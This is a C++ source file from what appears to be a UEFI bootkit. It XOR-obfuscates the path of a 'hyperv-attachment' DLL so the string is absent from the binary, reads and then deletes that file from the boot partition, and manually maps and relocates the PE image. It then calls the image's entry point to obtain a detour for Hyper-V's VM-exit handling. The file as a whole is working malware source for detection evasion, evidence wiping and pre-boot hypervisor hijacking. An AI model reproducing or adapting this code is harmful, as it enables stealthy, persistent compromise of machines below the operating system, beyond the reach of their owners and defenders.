#include "hva.hpp"
#include "../hvloader/hvloader.hpp"
#include "../arch/cpu.hpp"
#include "../efi/boot.hpp"
#include "../mem/heap.hpp"

#include <pe/image.hpp>
#include <boot_info.hpp>

namespace
{
	// build the payload path at runtime so the literal never appears in the binary
	void build_hva_path(CHAR16* out) noexcept
	{
		const CHAR16 enc[] = {
			0x5C^0x11, 0x65^0x11, 0x66^0x11, 0x69^0x11, 0x5C^0x11,
			0x6D^0x11, 0x69^0x11, 0x63^0x11, 0x72^0x11, 0x6F^0x11,
			0x73^0x11, 0x6F^0x11, 0x66^0x11, 0x74^0x11, 0x5C^0x11,
			0x62^0x11, 0x6F^0x11, 0x6F^0x11, 0x74^0x11, 0x5C^0x11,
			0x68^0x11, 0x79^0x11, 0x70^0x11, 0x65^0x11, 0x72^0x11,
			0x76^0x11, 0x2D^0x11, 0x61^0x11, 0x74^0x11, 0x74^0x11,
			0x61^0x11, 0x63^0x11, 0x68^0x11, 0x6D^0x11, 0x65^0x11,
			0x6E^0x11, 0x74^0x11, 0x2E^0x11, 0x64^0x11, 0x6C^0x11,
			0x6C^0x11,
		};
		for (int i = 0; i < 41; ++i)
			out[i] = static_cast<CHAR16>(enc[i] ^ 0x11);
		out[41] = 0;
	}

	std::uintptr_t hva_entry_point = 0;

	cstd::expected<cstd::vector<std::uint8_t>, efi::status> read_and_delete() noexcept
	{
		CHAR16 path[48]{};
		build_hva_path(path);
		auto file = efi::boot_partition.open(path);

		if (!file)
			return cstd::unexpected(file.error());

		const auto file_buf = file->read();

		file->delete_();

		return file_buf;
	}

	// returns entry point
	std::uintptr_t alloc_and_map(const pe::image* const file_img)
	{
		const phys_addr base_addr = mem::heap::alloc_page_aligned(file_img->size());
		const auto virt_img = reinterpret_cast<pe::image*>(base_addr);
		
		const std::size_t hdrs_size = file_img->nt_hdrs()->optional_hdr.size_of_headers;

		cstd::crt::memcpy(virt_img->as(), file_img->as(), hdrs_size);

		for (const auto& sec : file_img->sections())
		{
			const auto dest = virt_img->as() + sec.virtual_address;
			const auto src = file_img->as<const std::uint8_t*>() + sec.pointer_to_raw_data;

			cstd::crt::memcpy(dest, src, sec.size_of_raw_data);
		}

		const std::uintptr_t hva_base = hva_identity_map_base() + base_addr;

		const std::uintptr_t delta = hva_base - file_img->base_addr();

		for (const auto reloc : virt_img->relocs())
		{
			if (reloc.type != pe::reloc_type::dir64)
				continue;

			*reinterpret_cast<std::uintptr_t*>(virt_img->as() + reloc.loc.rva()) += delta;
		}

		return hva_base + virt_img->entry_point();
	}
}

efi::status hva::load_from_disk()
{
	const auto file_buf = read_and_delete();

	if (!file_buf)
		return file_buf.error();

	const auto file_img = reinterpret_cast<const pe::image*>(file_buf->data());

	hva_entry_point = alloc_and_map(file_img);

	return efi::success;
}

std::uint8_t* hva::call_entry_point(const boot_info& bi)
{
	using entry_point_fn = std::uint8_t*(*)(const boot_info&);

	const auto ep = reinterpret_cast<entry_point_fn>(hva_entry_point);

	std::uint8_t* const vmexit_detour = ep(bi);

	return vmexit_detour;
}
